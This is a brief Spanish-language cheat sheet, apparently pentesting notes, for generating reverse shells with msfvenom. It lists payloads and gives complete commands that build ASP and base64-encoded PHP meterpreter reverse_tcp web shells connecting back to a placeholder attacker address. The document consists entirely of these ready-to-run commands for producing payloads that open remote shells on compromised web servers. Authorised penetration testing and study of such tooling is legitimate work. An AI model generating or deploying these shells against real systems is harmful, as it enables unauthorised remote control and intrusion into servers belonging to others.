# Creación de shells con msfvenom
* Listar payloads

```
msfvenom -l payloads
```
* Shell en ASP

```
msfvenom -p windows/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -f asp > shell.asp
```
* Shell en PHP (**IMPORTANTE**: Añadir en el archivo resultante `<?php` y `?>`)

```
msfvenom -p php/meterpreter/reverse_tcp LHOST=X.X.X.X LPORT=YYYY -e php/base64 -f raw > shell.php
```